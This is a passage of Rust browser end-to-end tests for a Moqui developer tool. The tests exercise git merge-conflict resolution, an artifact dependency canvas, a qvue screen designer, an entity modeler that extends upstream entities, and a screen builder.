        &["init", "-q", "--bare", "-b", "main", remote.to_str().unwrap()],
    );
    git(&site, &["remote", "add", "origin", remote.to_str().unwrap()]);
    git(&site, &["push", "-q", "-u", "origin", "main"]);
    // a teammate's change to line five, pushed; ours to the same line, committed here
    git(
        &gate.runtime,
        &["clone", "-q", remote.to_str().unwrap(), other.to_str().unwrap()],
    );
    std::fs::write(other.join("notes.txt"), notes.replace("five\n", "FIVE (theirs)\n")).unwrap();
    git(&other, &["commit", "-q", "-am", "Theirs"]);
    git(&other, &["push", "-q", "origin", "main"]);
    std::fs::write(site.join("notes.txt"), notes.replace("five\n", "FIVE (ours)\n")).unwrap();
    git(&site, &["commit", "-q", "-am", "Ours"]);
    // two changes to another file, for a hunk staged alone
    std::fs::write(
        site.join("hunks.txt"),
        notes.replace("two\n", "TWO\n").replace("eleven\n", "ELEVEN\n"),
    )
    .unwrap();

    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.navigate(&format!("{base}/qapps/dev/Workspace?rootId=my-site"));
    browser.wait_for(
        "the git status",
        "(document.getElementById('DevChangeCount') || {innerText: ''}).innerText.indexOf('1 changed') >= 0",
        WAIT,
    );
    // Changes: the file's two hunks, the second staged alone
    browser.click("Changes", &by_text(".m-dev-tabs .q-tab", "Changes 1"));
    browser.click(
        "hunks.txt",
        "document.querySelector('#DevChanges [data-path=\"hunks.txt\"] a')",
    );
    browser.wait_for(
        "the two hunks",
        "document.querySelectorAll('#DevHunks [data-hunk]').length === 2",
        WAIT,
    );
    browser.click(
        "Stage the second",
        &by_text("#DevHunks [data-hunk=\"1\"] button", "Stage"),
    );
    browser.wait_for(
        "the file in both groups",
        "document.querySelectorAll('#DevChanges [data-path=\"hunks.txt\"]').length === 2",
        WAIT,
    );
    let staged = git(&site, &["diff", "--cached"]);
    assert!(staged.contains("+ELEVEN") && !staged.contains("+TWO"), "{staged}");
    // committed (git merges only with nothing staged), the other hunk left in the work tree
    let summary = |browser: &mut Browser, text: &str| {
        browser.eval(&format!(
            "(() => {{ const input = document.querySelector('#DevChanges input.q-field__native'); input.value = {text:?}; \
             input.dispatchEvent(new Event('input')); return true; }})()"
        ));
    };
    summary(&mut browser, "Eleven");
    browser.click("Commit", "document.getElementById('DevCommit')");
    browser.wait_for(
        "the hunk committed",
        "document.querySelectorAll('#DevChanges [data-path=\"hunks.txt\"]').length === 1",
        WAIT,
    );
    assert!(git(&site, &["show", "HEAD"]).contains("+ELEVEN"));

    // Pull: it cannot fast-forward, so a merge is offered; it stops at the conflict
    browser.click("Pull", &by_text(".m-dev-repo-bar button", "Pull"));
    browser.wait_for(
        "the merge offer",
        &format!("!!{}", by_text(".q-dialog button", "Merge")),
        WAIT,
    );
    let refused = browser.take_problems();
    assert!(
        refused.iter().all(|problem| format!("{problem:?}").contains("/pull")),
        "{refused:#?}"
    );
    browser.click("Merge", &by_text(".q-dialog button", "Merge"));
    browser.wait_for(
        "the conflict view",
        "!!document.querySelector('#DevConflict[data-path=\"notes.txt\"] .m-dev-conflict-chip') \
         && !!document.querySelector('#DevConflictResult .m-code-editor[data-state=ready], #DevConflictResult[data-state=ready]')",
        WAIT,
    );
    browser.wait_for(
        "the operation banner",
        "!!document.getElementById('DevOperationBanner')",
        WAIT,
    );
    // the merge's notes and the status banner settle the layout first
    browser.pump(Duration::from_millis(1500));
    browser.click("Theirs", &by_text("#DevConflict [data-region=\"0\"] button", "Theirs"));
    browser.wait_for(
        "no conflict left",
        "!document.querySelector('#DevConflict .m-dev-conflict-chip')",
        WAIT,
    );
    browser.click("Mark resolved", "document.getElementById('DevMarkResolved')");
    browser.wait_for(
        "the conflict view closed",
        "!document.getElementById('DevConflict')",
        WAIT,
    );
    browser.wait_for(
        "the operation still open",
        "!!document.getElementById('DevOperationBanner')",
        WAIT,
    );
    assert_eq!(
        std::fs::read_to_string(site.join("notes.txt")).unwrap(),
        notes.replace("five\n", "FIVE (theirs)\n")
    );
    // Commit makes the merge commit
    summary(&mut browser, "Merge the upstream");
    // Closing the conflict view starts a status refresh; wait until its staged entry enables Commit.
    browser.wait_for(
        "the resolved change ready to commit",
        "!document.getElementById('DevCommit').disabled",
        WAIT,
    );
    browser.click("Commit", "document.getElementById('DevCommit')");
    browser.wait_for("the merge done", "!document.getElementById('DevOperationBanner')", WAIT);
    assert_eq!(git(&site, &["log", "-1", "--format=%P"]).split_whitespace().count(), 2);
    assert_clean(&mut browser, "the conflict resolved");
}

/// The Artifact Browser canvas (plans/archive/design-dev-aide.md P9, 7.3): a service in the center with what uses it to its left
/// and what it uses to its right; a row of each side expanded into a second generation, joined by a connector; the
/// orientation flipped to down and back; a card collapsed again.
#[cfg(feature = "devtools")]
#[test]
fn the_artifact_browser_expands_and_flips_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let entities = r#"<entities>
    <entity entity-name="Widget" package="mysite"><field name="widgetId" type="id" is-pk="true"/><field name="partId" type="id"/>
        <relationship type="one" related="mysite.Part"/></entity>
    <entity entity-name="Part" package="mysite"><field name="partId" type="id" is-pk="true"/></entity>
</entities>"#;
    let services = r#"<services>
    <service verb="get" noun="Widget"><in-parameters><parameter name="widgetId"/></in-parameters>
        <actions><entity-find-one entity-name="mysite.Widget" value-field="widget"/></actions></service>
    <service verb="show" noun="Widget"><actions><service-call name="mysite.Widgets.get#Widget"/></actions></service>
</services>"#;
    let screen = r#"<screen><transition name="show"><service-call name="mysite.Widgets.show#Widget"/><default-response url="."/></transition>
    <widgets><label text="Widgets"/></widgets></screen>"#;
    let files = [
        (
            "components/addon/my-site/component.xml",
            r#"<component name="my-site"/>"#,
        ),
        ("components/addon/my-site/entity/MySiteEntities.xml", entities),
        ("components/addon/my-site/service/mysite/Widgets.xml", services),
        ("components/addon/my-site/screen/MySite/WidgetPage.xml", screen),
    ];
    let security = include_str!("../../../runtime/components/dev/dev-aide/data/DevAideSecurityData.xml");
    let dev_aide = std::fs::canonicalize(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../runtime/components/dev/dev-aide"
    ))
    .unwrap();
    let gate = common::start_with_files_and_links(
        "browser-dev-aide-browse",
        Some(security),
        &[
            ("moqui_conf__instance__purpose", "dev"),
            ("moqui_conf__dev_aide__site_component", "my-site"),
        ],
        &files,
        &[(dev_aide.to_str().unwrap(), "components/dev/dev-aide")],
    );
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.navigate(&format!(
        "{base}/qapps/dev/Artifacts/Browse?artifactId=service%3Amysite.Widgets.get%23Widget"
    ));
    let card =
        |side: &str, row: &str| format!("!!document.querySelector('[data-card=\"{side}\"] [data-row=\"{row}\"]')");
    browser.wait_for(
        "the users' card",
        &card("c:in", "service:mysite.Widgets.show#Widget"),
        WAIT,
    );
    browser.wait_for("the uses' card", &card("c:out", "entity:mysite.Widget"), WAIT);
    // a second generation on each side, each joined to its row; the canvas settles first (measured, then fitted)
    browser.pump(Duration::from_millis(1000));
    browser.click(
        "expand show#Widget",
        "document.querySelector('[data-card=\"c:in\"] [data-expand=\"service:mysite.Widgets.show#Widget\"]')",
    );
    browser.wait_for(
        "show#Widget's users",
        "!!document.querySelector('[data-generation=\"-2\"] [data-row*=\"WidgetPage\"]')",
        WAIT,
    );
    browser.pump(Duration::from_millis(800));
    browser.click(
        "expand Widget",
        "document.querySelector('[data-card=\"c:out\"] [data-expand=\"entity:mysite.Widget\"]')",
    );
    browser.wait_for(
        "Widget's uses",
        "!!document.querySelector('[data-generation=\"2\"] [data-row=\"entity:mysite.Part\"]')",
        WAIT,
    );
    browser.wait_for(
        "four connectors",
        "document.querySelectorAll('[data-connector]').length === 4",
        WAIT,
    );
    let across = browser.eval(
        "(() => { const a = document.querySelector('[data-generation=\"-2\"]'), b = document.querySelector('[data-generation=\"2\"]'); \
         return parseFloat(a.style.left) < 0 && parseFloat(b.style.left) > 0; })()",
    );
    assert_eq!(across, serde_json::json!(true));
    assert_clean(&mut browser, "the browser across");
    if let Some(dir) = std::env::var_os("MOQUI_DEV_SHOTS") {
        use base64::Engine as _;
        let dir = std::path::PathBuf::from(dir);
        std::fs::create_dir_all(&dir).unwrap();
        let mut save = |browser: &mut Browser, name: &str| {
            browser.pump(Duration::from_millis(600));
            let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
            let bytes = base64::engine::general_purpose::STANDARD
                .decode(shot["data"].as_str().unwrap())
                .unwrap();
            std::fs::write(dir.join(format!("{name}.png")), bytes).unwrap();
        };
        save(&mut browser, "browser-light");
        browser.eval("Quasar.Dark.set(true)");
        save(&mut browser, "browser-dark");
        browser.eval("Quasar.Dark.set(false)");
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": 390, "height": 844, "deviceScaleFactor": 1, "mobile": true}),
        );
        save(&mut browser, "browser-390");
        browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    }
    // down: users above, uses below; then across again
    browser.pump(Duration::from_millis(500));
    browser.click("Down", &by_text("#DevBrowserOrientation button", "Down"));
    browser.wait_for(
        "the generations stacked down",
        "(() => { const a = document.querySelector('[data-generation=\"-2\"]'), b = document.querySelector('[data-generation=\"2\"]'); \
         return a && b && parseFloat(a.style.top) < 0 && parseFloat(b.style.top) > 0; })()",
        WAIT,
    );
    browser.click("Across", &by_text("#DevBrowserOrientation button", "Across"));
    browser.wait_for(
        "across again",
        "parseFloat(document.querySelector('[data-generation=\"2\"]').style.left) > 0",
        WAIT,
    );
    // collapse: the card and its connector go
    browser.pump(Duration::from_millis(800));
    browser.click(
        "collapse Widget",
        "document.querySelector('[data-card=\"c:out\"] [data-expand=\"entity:mysite.Widget\"]')",
    );
    browser.wait_for(
        "the card gone",
        "!document.querySelector('[data-generation=\"2\"]')",
        WAIT,
    );
    browser.wait_for(
        "three connectors",
        "document.querySelectorAll('[data-connector]').length === 3",
        WAIT,
    );
    assert_clean(&mut browser, "the browser");
}

/// A `.qvue` screen in its Design view (plans/archive/design-dev-aide.md P9, 11.4): the page renders in the canvas with its
/// template's elements stamped; selecting a button on the canvas and inserting a Quasar button after it changes the
/// buffer, and the canvas shows the new button before Save; Save writes the file.
#[cfg(feature = "devtools")]
#[test]
fn a_qvue_screen_is_designed_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let site_conf = r#"<moqui-conf><screen-facade><screen location="component://webroot/screen/webroot/apps.xml">
        <subscreens-item name="board" menu-title="Board" location="component://my-site/screen/MySite/Board.xml"/>
    </screen></screen-facade></moqui-conf>"#;
    let screen = r#"<screen require-authentication="true" render-modes="qvue">
    <widgets><render-mode><text type="qvue" location="component://my-site/screen/MySite/Board.qvue" template="false"/></render-mode></widgets>
</screen>
"#;
    let qvue = "<template>\n<div class=\"q-pa-md\" id=\"BoardPage\">\n    <q-btn label=\"Saved one\" id=\"BoardSaved\"></q-btn>\n</div>\n</template>\n<script>module.exports = {};</script>\n";
    let files = [
        (
            "components/addon/my-site/component.xml",
            r#"<component name="my-site"/>"#,
        ),
        ("components/addon/my-site/MoquiConf.xml", site_conf),
        ("components/addon/my-site/screen/MySite/Board.xml", screen),
        ("components/addon/my-site/screen/MySite/Board.qvue", qvue),
    ];
    // the app's screen for admins, as an app's seed data grants it
    let security = include_str!("../../../runtime/components/dev/dev-aide/data/DevAideSecurityData.xml").replace(
        "</entity-facade-xml>",
        r#"    <moqui.security.ArtifactGroup artifactGroupId="BOARD_APP" description="Board"/>
    <moqui.security.ArtifactGroupMember artifactGroupId="BOARD_APP" artifactTypeEnumId="AT_XML_SCREEN"
            artifactName="component://my-site/screen/MySite/Board.xml" inheritAuthz="Y"/>
    <moqui.security.ArtifactAuthz artifactAuthzId="BOARD_APP_ADMIN" artifactGroupId="BOARD_APP" userGroupId="ADMIN"
            authzTypeEnumId="AUTHZT_ALWAYS" authzActionEnumId="AUTHZA_ALL"/>
</entity-facade-xml>"#,
    );
    let dev_aide = std::fs::canonicalize(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../runtime/components/dev/dev-aide"
    ))
    .unwrap();
    let gate = common::start_with_files_and_links(
        "browser-dev-aide-qvue",
        Some(&security),
        &[
            ("moqui_conf__instance__purpose", "dev"),
            ("moqui_conf__dev_aide__site_component", "my-site"),
        ],
        &files,
        &[(dev_aide.to_str().unwrap(), "components/dev/dev-aide")],
    );
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.navigate(&format!(
        "{base}/qapps/dev/Workspace?rootId=my-site&path=screen/MySite/Board.qvue&view=qvue"
    ));
    let in_frame = |what: &str| {
        format!("(() => {{ const doc = (document.getElementById('DevQvueFrame') || {{}}).contentDocument; return !!(doc && {what}); }})()")
    };
    browser.wait_for(
        "the stamped button in the canvas",
        &in_frame("doc.querySelector('[data-m-src$=\"Board.qvue:3:5\"]')"),
        WAIT,
    );
    browser.pump(Duration::from_millis(800));
    // the button selected on the canvas: its frame-relative place clicked in the page
    browser.eval(
        "(() => { const frame = document.getElementById('DevQvueFrame'); const el = frame.contentDocument.querySelector('[data-m-src$=\"Board.qvue:3:5\"]'); \
         el.dispatchEvent(new frame.contentWindow.MouseEvent('click', {bubbles: true, cancelable: true})); return true; })()",
    );
    browser.wait_for(
        "the selection",
        "(document.querySelector('#DevQvuePanel .text-subtitle2') || {innerText: ''}).innerText.indexOf('<q-btn> line 3') >= 0",
        WAIT,
    );
    browser.click(
        "Button",
        "document.querySelector('#DevQvuePanel [data-snippet=\"Button\"]')",
    );
    browser.click("After", &by_text(".q-menu .q-item", "After"));
    browser.wait_for(
        "the new button in the buffer",
        "document.querySelectorAll('#DevQvuePanel [data-element=\"q-btn\"]').length === 2",
        WAIT,
    );
    browser.wait_for(
        "the new button on the canvas before Save",
        &in_frame("doc.querySelectorAll('[data-m-src*=\"Board.qvue:\"]').length >= 3 && doc.body.innerText.indexOf('Button') >= 0"),
        WAIT,
    );
    let on_disk =
        std::fs::read_to_string(gate.runtime.join("components/addon/my-site/screen/MySite/Board.qvue")).unwrap();
    assert!(!on_disk.contains("label=\"Button\""), "nothing saved yet: {on_disk}");
    browser.click("Save", "document.getElementById('DevSave')");
    browser.wait_for(
        "the file saved",
        "!document.querySelector('.m-dev-editor-tab .m-dev-dirty')",
        WAIT,
    );
    let saved =
        std::fs::read_to_string(gate.runtime.join("components/addon/my-site/screen/MySite/Board.qvue")).unwrap();
    assert!(saved.contains("<q-btn label=\"Saved one\" id=\"BoardSaved\"></q-btn>\n    <q-btn unelevated no-caps color=\"primary\" label=\"Button\"></q-btn>"), "{saved}");
    assert_clean(&mut browser, "the qvue design");
}

/// The entity modeler (plans/archive/design-dev-aide.md P5, 8): an upstream entity opens in its view from Entities, with its
/// edits going to the site's extend-entity (D17); Add field by its kind shows the field at once (unsaved), and Save
/// writes the site's entity file, relinks the model and adds the column with no restart; a Picklist writes its field,
/// its relationship and its seed records in one Save, the records load, and a site screen's drop-down shows them.
#[test]
fn the_entity_modeler_extends_an_upstream_entity_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let upstream_entities = "<entities>\n    <!-- the app's widgets -->\n    <entity entity-name=\"Widget\" package=\"upapp\">\n        <field name=\"widgetId\" type=\"id\" is-pk=\"true\"/>\n        <field name=\"widgetName\" type=\"text-medium\"/>\n    </entity>\n</entities>\n";
    let site_conf = r#"<moqui-conf><screen-facade><screen location="component://webroot/screen/webroot/apps.xml">
        <subscreens-item name="mysite" menu-title="My Site" location="component://my-site/screen/MySite.xml"/>
    </screen></screen-facade></moqui-conf>"#;
    let site_screen = r#"<screen require-authentication="true">
    <widgets>
        <form-single name="WidgetForm" transition=".">
            <field name="priorityEnumId"><default-field title="Priority"><drop-down allow-empty="true">
                <entity-options key="${enumId}" text="${description}"><entity-find entity-name="moqui.basic.Enumeration">
                    <econdition field-name="enumTypeId" value="WidgetPriority"/><order-by field-name="sequenceNum"/></entity-find></entity-options>
            </drop-down></default-field></field>
        </form-single>
    </widgets>
</screen>"#;
    let files = [
        (
            "components/addon/my-site/component.xml",
            r#"<component name="my-site"/>"#,
        ),
        ("components/addon/my-site/MoquiConf.xml", site_conf),
        ("components/addon/my-site/screen/MySite.xml", site_screen),
        (
            "components/addon/upstream-app/component.xml",
            r#"<component name="upstream-app"/>"#,
        ),
        ("components/addon/upstream-app/entity/UpEntities.xml", upstream_entities),
    ];
    // the site's screen, for ADMIN
    let security = include_str!("../../../runtime/components/dev/dev-aide/data/DevAideSecurityData.xml").replace(
        "</entity-facade-xml>",
        r#"    <moqui.security.ArtifactGroup artifactGroupId="MY_SITE_APP" description="My site"/>
    <moqui.security.ArtifactGroupMember artifactGroupId="MY_SITE_APP" artifactName="component://my-site/screen/MySite.xml" artifactTypeEnumId="AT_XML_SCREEN" inheritAuthz="Y"/>
    <moqui.security.ArtifactAuthz artifactAuthzId="MY_SITE_APP_ADMIN" userGroupId="ADMIN" artifactGroupId="MY_SITE_APP" authzTypeEnumId="AUTHZT_ALWAYS" authzActionEnumId="AUTHZA_ALL"/>
</entity-facade-xml>"#,
    );
    let dev_aide = std::fs::canonicalize(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../runtime/components/dev/dev-aide"
    ))
    .unwrap();
    let gate = common::start_with_files_and_links(
        "browser-dev-aide-entity",
        Some(&security),
        &[
            ("moqui_conf__instance__purpose", "dev"),
            ("moqui_conf__dev_aide__site_component", "my-site"),
            // upstream components are locked, for the extensions this makes instead
            ("moqui_conf__dev_aide__developed_default", "false"),
        ],
        &files,
        &[(dev_aide.to_str().unwrap(), "components/dev/dev-aide")],
    );
    for (name, value) in [
        ("GIT_CONFIG_GLOBAL", "/dev/null"),
        ("GIT_CONFIG_NOSYSTEM", "1"),
        ("GIT_COMMITTER_NAME", "Dev Server"),
        ("GIT_COMMITTER_EMAIL", "server@example.com"),
        ("GIT_AUTHOR_NAME", "Setup"),
        ("GIT_AUTHOR_EMAIL", "setup@example.com"),
    ] {
        std::env::set_var(name, value);
    }
    for component in ["my-site", "upstream-app"] {
        let dir = gate.runtime.join("components/addon").join(component);
        for args in [
            &["init", "-q", "-b", "main"][..],
            &["add", "-A"][..],
            &["commit", "-q", "-m", "Start"][..],
        ] {
            assert!(std::process::Command::new("git")
                .args(args)
                .current_dir(&dir)
                .status()
                .unwrap()
                .success());
        }
    }
    let facade = gate.server.factory().entity().unwrap();
    let columns = |facade: &moqui_core::entity::EntityFacade| -> Vec<String> {
        facade
            .table_columns("upapp.Widget")
            .unwrap()
            .into_iter()
            .map(|(name, _)| name.to_ascii_lowercase())
            .collect()
    };
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);

    // Entities lists it; its view says where the edits go
    browser.navigate(&format!("{base}/qapps/dev/TechnicalDesign/DataModel?filter=Widget"));
    browser.wait_for("the entity list", "document.body.innerText.indexOf('upapp') >= 0", WAIT);
    browser.navigate(&format!(
        "{base}/qapps/dev/TechnicalDesign/DataModel/Edit?artifact=entity:upapp.Widget"
    ));
    browser.wait_for(
        "the entity view",
        "!!document.querySelector('#DevEntityView [data-field=widgetName]') \
         && (document.getElementById('DevEntityTarget') || {innerText: ''}).innerText.indexOf('Extending in my-site') >= 0",
        WAIT,
    );
    let pick_kind = |browser: &mut Browser, kind: &str| {
        browser.click(
            kind,
            &format!(
                "[...document.querySelectorAll('#DevFieldKind button')].find(b => b.innerText.trim() === '{kind}')"
            ),
        );
    };
    let add_field = |browser: &mut Browser, kind: &str, words: &str| {
        browser.click("Add field", "document.getElementById('DevAddField')");
        browser.wait_for(
            "the Add field dialog",
            "!!document.getElementById('DevFieldWords')",
            WAIT,
        );
        pick_kind(browser, kind);
        browser.click("What it holds", "document.getElementById('DevFieldWords')");
        browser.type_text(words);
    };

    // a Date field: shown unsaved at once, then saved through the site's extend-entity
    add_field(&mut browser, "Date", "Due date");
    browser.wait_for(
        "its name",
        "(document.getElementById('DevFieldName') || {value: ''}).value === 'dueDate'",
        WAIT,
    );
    browser.click("Add", "document.getElementById('DevFieldAdd')");
    browser.wait_for(
        "the unsaved field",
        "!!document.querySelector('#DevEntityView [data-field=dueDate]') && document.querySelector('#DevEntityView [data-field=dueDate]').innerText.indexOf('unsaved') >= 0",
        WAIT,
    );
    assert!(!columns(&facade).contains(&"due_date".to_string()));
    browser.wait_for("the dialog closed", "!document.querySelector('.q-dialog')", WAIT);
    browser.click("Save", "document.getElementById('DevSave')");
    browser.wait_for(
        "the saved field from my-site",
        "!!document.querySelector('#DevEntityView [data-field=dueDate]') && document.querySelector('#DevEntityView [data-field=dueDate]').innerText.indexOf('unsaved') < 0 \
         && document.querySelector('#DevEntityView [data-field=dueDate]').innerText.indexOf('my-site') >= 0",
        WAIT,
    );
    let site_file =
        std::fs::read_to_string(gate.runtime.join("components/addon/my-site/entity/MySiteEntities.xml")).unwrap();
    assert!(
        site_file.contains("<extend-entity entity-name=\"Widget\" package=\"upapp\">"),
        "{site_file}"
    );
    assert!(
        site_file.contains("<field name=\"dueDate\" type=\"date\"/>"),
        "{site_file}"
    );
    assert!(
        columns(&facade).contains(&"due_date".to_string()),
        "the column without a restart"
    );
    assert!(
        std::fs::read_to_string(gate.runtime.join("components/addon/upstream-app/entity/UpEntities.xml")).unwrap()
            == upstream_entities
    );

    // a Picklist: its field, relationship and seed records in one Save; the records load
    add_field(&mut browser, "Picklist", "Priority");
    browser.click("the values", "document.getElementById('DevPicklistValues')");
    browser.type_text("High\nLow");
    browser.wait_for(
        "its name",
        "(document.getElementById('DevFieldName') || {value: ''}).value === 'priorityEnumId'",
        WAIT,
    );
    browser.click("Add", "document.getElementById('DevFieldAdd')");
    browser.wait_for(
        "the unsaved picklist field",
        "!!document.querySelector('#DevEntityView [data-field=priorityEnumId]')",
        WAIT,
    );
    browser.wait_for("the dialog closed", "!document.querySelector('.q-dialog')", WAIT);
    browser.click("Save", "document.getElementById('DevSave')");
    let seed = gate.runtime.join("components/addon/my-site/data/MySiteSeedData.xml");
    browser.wait_for(
        "the picklist saved",
        "!!document.querySelector('#DevEntityView [data-field=priorityEnumId]') && document.querySelector('#DevEntityView [data-field=priorityEnumId]').innerText.indexOf('unsaved') < 0",
        WAIT,
    );
    let seed_text = std::fs::read_to_string(&seed).unwrap();
    assert!(seed_text.contains("enumTypeId=\"WidgetPriority\""), "{seed_text}");
    assert!(seed_text.contains("description=\"High\""), "{seed_text}");
    assert!(columns(&facade).contains(&"priority_enum_id".to_string()));
    let site_file =
        std::fs::read_to_string(gate.runtime.join("components/addon/my-site/entity/MySiteEntities.xml")).unwrap();
    assert!(site_file.contains("related=\"moqui.basic.Enumeration\""), "{site_file}");
    let loaded = || {
        let context = gate.server.factory().new_context();
        let _entered = context.enter();
        let _authz = context.disable_authz();
        facade
            .find("moqui.basic.Enumeration")
            .unwrap()
            .eq("enumTypeId", moqui_lib::object::Value::string("WidgetPriority"))
            .count()
            .unwrap()
    };
    for _ in 0..50 {
        if loaded() == 2 {
            break;
        }
        browser.pump(Duration::from_millis(100));
    }
    assert_eq!(loaded(), 2, "the seed records loaded after the save");
    assert_clean(&mut browser, "the entity modeler");
    if let Some(dir) = std::env::var_os("MOQUI_DEV_SHOTS") {
        use base64::Engine as _;
        let dir = std::path::PathBuf::from(dir);
        std::fs::create_dir_all(&dir).unwrap();
        let mut save = |browser: &mut Browser, name: &str| {
            browser.pump(Duration::from_millis(600));
            let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
            let bytes = base64::engine::general_purpose::STANDARD
                .decode(shot["data"].as_str().unwrap())
                .unwrap();
            std::fs::write(dir.join(format!("{name}.png")), bytes).unwrap();
        };
        save(&mut browser, "entity-view-light");
        browser.eval("Quasar.Dark.set(true)");
        save(&mut browser, "entity-view-dark");
        browser.eval("Quasar.Dark.set(false)");
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": 390, "height": 844, "deviceScaleFactor": 1, "mobile": true}),
        );
        save(&mut browser, "entity-view-390");
        browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    }

    // the site's drop-down shows the picklist's values
    browser.navigate(&format!("{base}/qapps/mysite"));
    browser.wait_for(
        "the site form",
        "!!document.querySelector('#WidgetForm_priorityEnumId, [name=priorityEnumId], .q-select')",
        WAIT,
    );
    browser.click("the drop-down", "document.querySelector('.q-select .q-field__control')");
    browser.wait_for(
        "its options",
        "[...document.querySelectorAll('.q-menu .q-item')].map(i => i.innerText.trim()).join('|').indexOf('High|Low') >= 0",
        WAIT,
    );
    assert_clean(&mut browser, "the site form");
}

/// The screen builder (plans/archive/design-dev-aide.md P6, 11, F10): an upstream app page opened in the builder (what "Open in
/// screen builder" opens) renders on the canvas with each widget stamped with its source; selecting a list cell offers
/// Add column, which writes a form-list merge into the site's screen-extend and shows the column on the canvas before
/// Save (the buffer through F14) and after; a field added to a form with a field-layout lands in the layout after the
/// selected field; an unnamed container is reported with its nearest named anchor.
#[test]
fn the_screen_builder_extends_an_upstream_list_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let upstream_entities = "<entities>\n    <entity entity-name=\"Widget\" package=\"upapp\">\n        <field name=\"widgetId\" type=\"id\" is-pk=\"true\"/>\n        <field name=\"widgetName\" type=\"text-medium\"/>\n    </entity>\n</entities>\n";
    let upstream_conf = r#"<moqui-conf><screen-facade><screen location="component://webroot/screen/webroot/apps.xml">
        <subscreens-item name="upapp" menu-title="Up App" location="component://upstream-app/screen/UpApp.xml"/>
    </screen></screen-facade></moqui-conf>"#;
    let upstream_screen = r#"<screen require-authentication="true">
    <actions><entity-find entity-name="upapp.Widget" list="widgetList"><order-by field-name="widgetId"/></entity-find></actions>
    <widgets>
        <container-box name="WidgetBox"><box-header title="Widgets"/><box-body>
            <form-list name="WidgetList" list="widgetList" skip-form="true">
                <field name="widgetId"><default-field title="Id"><display/></default-field></field>
                <field name="widgetName"><default-field title="Name"><display/></default-field></field>
            </form-list>
        </box-body></container-box>
        <form-single name="WidgetForm" transition=".">
            <field name="widgetId"><default-field title="Id"><text-line/></default-field></field>
            <field name="widgetName"><default-field title="Name"><text-line/></default-field></field>
            <field name="submitButton"><default-field title="Save"><submit/></default-field></field>
            <field-layout><field-row><field-ref name="widgetId"/><field-ref name="widgetName"/></field-row><field-ref name="submitButton"/></field-layout>
        </form-single>
        <container name="Notes"><label text="Notes here"/></container>
        <container><label text="Unnamed content"/></container>
    </widgets>
</screen>"#;
    let files = [
        (
            "components/addon/my-site/component.xml",
            r#"<component name="my-site"/>"#,
        ),
        (
            "components/addon/upstream-app/component.xml",
            r#"<component name="upstream-app"/>"#,
        ),
        ("components/addon/upstream-app/MoquiConf.xml", upstream_conf),
        ("components/addon/upstream-app/entity/UpEntities.xml", upstream_entities),
        ("components/addon/upstream-app/screen/UpApp.xml", upstream_screen),
    ];
    let security = include_str!("../../../runtime/components/dev/dev-aide/data/DevAideSecurityData.xml").replace(
        "</entity-facade-xml>",
        r#"    <moqui.security.ArtifactGroup artifactGroupId="UP_APP" description="Up app"/>
    <moqui.security.ArtifactGroupMember artifactGroupId="UP_APP" artifactName="component://upstream-app/screen/UpApp.xml" artifactTypeEnumId="AT_XML_SCREEN" inheritAuthz="Y"/>
    <moqui.security.ArtifactAuthz artifactAuthzId="UP_APP_ADMIN" userGroupId="ADMIN" artifactGroupId="UP_APP" authzTypeEnumId="AUTHZT_ALWAYS" authzActionEnumId="AUTHZA_ALL"/>
    <upapp.Widget widgetId="W1" widgetName="First widget"/>
</entity-facade-xml>"#,
    );
    let dev_aide = std::fs::canonicalize(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../runtime/components/dev/dev-aide"
    ))
    .unwrap();
    let gate = common::start_with_files_and_links(
        "browser-dev-aide-screen",
        Some(&security),
        &[
            ("moqui_conf__instance__purpose", "dev"),
            ("moqui_conf__dev_aide__site_component", "my-site"),
            // upstream components are locked, for the extensions this makes instead
            ("moqui_conf__dev_aide__developed_default", "false"),
        ],
        &files,
        &[(dev_aide.to_str().unwrap(), "components/dev/dev-aide")],
    );
    for (name, value) in [
        ("GIT_CONFIG_GLOBAL", "/dev/null"),
        ("GIT_CONFIG_NOSYSTEM", "1"),
        ("GIT_COMMITTER_NAME", "Dev Server"),
        ("GIT_COMMITTER_EMAIL", "server@example.com"),
        ("GIT_AUTHOR_NAME", "Setup"),
        ("GIT_AUTHOR_EMAIL", "setup@example.com"),
    ] {
        std::env::set_var(name, value);
    }
    for component in ["my-site", "upstream-app"] {
        let dir = gate.runtime.join("components/addon").join(component);
        for args in [
            &["init", "-q", "-b", "main"][..],
            &["add", "-A"][..],
            &["commit", "-q", "-m", "Start"][..],
        ] {
            assert!(std::process::Command::new("git")
                .args(args)
                .current_dir(&dir)
                .status()
                .unwrap()
                .success());
        }
    }
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    let frame = "document.getElementById('DevCanvasFrame').contentDocument";

    // the app page in the builder: the canvas stamped with the sources
    browser.navigate(&format!(
        "{base}/qapps/dev/Implementation/Screens/Design?page=%2Fqapps%2Fupapp"
    ));
    browser.wait_for(
        "the stamped canvas",
        &format!("!!document.getElementById('DevCanvasFrame') && !!{frame} && {frame}.body.innerText.indexOf('First widget') >= 0 \
                  && !!{frame}.querySelector('[data-m-src]')"),
        WAIT,
    );
    browser.wait_for(
        "extension mode",
        "(document.getElementById('DevScreenTarget') || {innerText: ''}).innerText.indexOf('Extension mode') >= 0",
        WAIT,
    );
    browser.wait_for(
        "the extension points",
        "(document.getElementById('DevExtensionPoints') || {innerText: ''}).innerText.indexOf('WidgetList') >= 0 \
